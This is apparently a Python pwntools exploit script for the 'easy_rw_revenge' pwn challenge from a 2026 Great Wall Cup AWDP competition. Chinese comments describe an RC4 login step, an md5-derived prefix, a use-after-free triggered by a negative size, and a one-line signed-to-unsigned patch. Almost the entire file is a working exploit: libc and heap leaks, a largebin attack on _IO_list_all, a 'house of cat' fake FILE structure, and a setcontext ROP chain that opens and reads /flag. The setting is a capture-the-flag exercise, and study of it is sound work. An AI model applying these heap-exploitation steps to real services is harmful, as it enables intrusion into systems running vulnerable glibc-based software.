#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
easy_rw_revenge —— 第三届「长城杯」防护赛半决赛（2026-03-22）AWDP-Pwn

来源：先知社区 hellor《2026 CISCN&长城杯半决赛 AWDP-PWN》
      https://xz.aliyun.com/news/91900

作者原 exp 原样保留。用法：
    需要 pwn1 / libc.so.6 在同目录，后端跑在 127.0.0.1:9999（经 proxy 前端）

前置两关：
  1) RC4 握手：用本机 libc 复现 key（srand(time(0)) + 32 次 rand()&0xff），
     明文 b"#welcome!_c1sCn_2026"，命令号 0xFFFF2525，拿 32 字节 cookie
  2) md5 爆破：目标 md5 前 6 位 "644000"，得到 8 位串 aaabUYkl
     => 资源前缀 b"rtsp://aaabUYkl/"

漏洞：size 为 int，传 -1 让 malloc 失败但不清旧指针 => UAF（仅 >=0x500 的块）
      4 个 0x510 铺好后 largebin attack 改 _IO_list_all，house of cat 做 ORW

补丁（防守）：jg short loc_18A7 -> jnb short loc_18A7（有符号改无符号）
"""

from pwn import *

context(log_level="debug", os="linux", arch="amd64")

pr = lambda x: success('\x1b[01;38;5;214m' + hex(x) + '\x1b[0m')
sl = lambda x: p.sendline(x)
s = lambda x: p.send(x)
rt = lambda x: p.recvuntil(x)
ru = lambda x: u64(p.recv(x).ljust(8, b'\x00'))
ri = lambda x: int(p.recv(x), 16)
it = lambda: p.interactive()

FILE = './pwn1'
IP = 'localhost'
PORT = 9999

p = remote(IP, PORT)
elf = ELF(FILE)
libc = ELF('./libc.so.6')

# 作者环境拿到的 cookie；换实例需重走 RC4 登录
cookie = (b'\xe8\xb0\xcd\xc9\xdd\x1e\xb4\xf3X\xcd\xa7\x16\x9c]M\xfb'
          b'\x80\n\x04\xacI\xc3A^Y\x0b\x0cRj\xc3\x0b\xdc')

start = b"rtsp://aaabUYkl/"


def restart():
    global p
    p.close()
    p = remote(IP, PORT)


def tel(command, size, idx, content):
    pay = (cookie + start + b'{'
           + ':'.join([command, str(size), str(idx)]).encode()
           + b':' + content + b'}')
    return p32(0x7F687985) + p64(0) + p32(len(pay)) + pay


def add(idx, size, content=b''):
    s(tel("add", size, idx, content))
    restart()


def edit(idx, content):
    s(tel("edit", idx, 0, content))
    restart()


def free(idx):
    s(tel("delete", idx, 0, b''))
    restart()


def show(idx):
    s(tel("show", idx, 0, b''))


def free2(idx):
    """负数 size 触发 UAF"""
    s(tel("add", -1, idx, b''))
    restart()


def pwn():
    add(0, 0x510)
    add(1, 0x510)
    add(2, 0x510)
    add(3, 0x510)

    free2(0)
    free2(2)

    show(0)
    libc.address = ru(6) - 0x21ace0
    pr(libc.address)
    restart()

    show(2)
    heap = ru(6)
    pr(heap)
    restart()

    free(1)
    free(3)

    large_size = 0x540
    small_size = 0x530
    su_large_size = 0x700

    rax = next(libc.search(asm("pop rax;ret")))
    rdi = next(libc.search(asm("pop rdi;ret")))
    rsi = next(libc.search(asm("pop rsi;ret")))
    rdx = next(libc.search(asm("pop rdx;pop r12;ret")))
    syscall = next(libc.search(asm("syscall;ret")))

    heap_addr = heap + 0x560
    pay = flat({
        0x0: heap_addr + 0xb0,
        0x8: b'/flag\x00\x00\0',
        0xa0: heap_addr + 0xb0,   # rsp
        0xa8: rax,                # rip
    }, filler=p64(heap))          # 填充必须是合法地址
    pay = pay.ljust(0xb0, b'\x00')

    addr = heap_addr + 0x8
    addr2 = heap_addr + 0x10

    pay += flat(rax, 257, rdi, -0x64, rsi, addr, rdx, 0, 0, syscall)      # openat
    pay += flat(rax, 0, rdi, 5, rsi, addr2, rdx, 0x30, 0, syscall)        # read
    pay += flat(rax, 1, rdi, 4, rsi, addr2, rdx, 0x30, 0, syscall)        # write

    add(4, large_size)
    add(1, 0x400, pay)

    fake_addr = heap + 0xa90 - 0x130
    pay2 = flat({
        0x20: p64(libc.sym["setcontext"] + 0x3d),
        0x38: p64(1),
        0x40: p64(heap_addr),
        0x78: p64(fake_addr + 0x50),
        0x90: p64(fake_addr + 0x30),
        0xb0: p64(1),
        0xc8: p64(libc.sym["_IO_wfile_jumps"] + 0x30),
        0x100: p64(fake_addr + 0x18),
    }, filler=b'\0')

    add(5, small_size, pay2)
    free2(4)
    add(3, su_large_size)

    free(5)

    IO_list_all = libc.sym["_IO_list_all"]
    edit(4, flat(0, libc.address + 0x21b120, 0, IO_list_all - 0x20))

    add(9, su_large_size)

    s(tel("delete", 0x10, 0, b''))
    it()


if __name__ == '__main__':
    pwn()
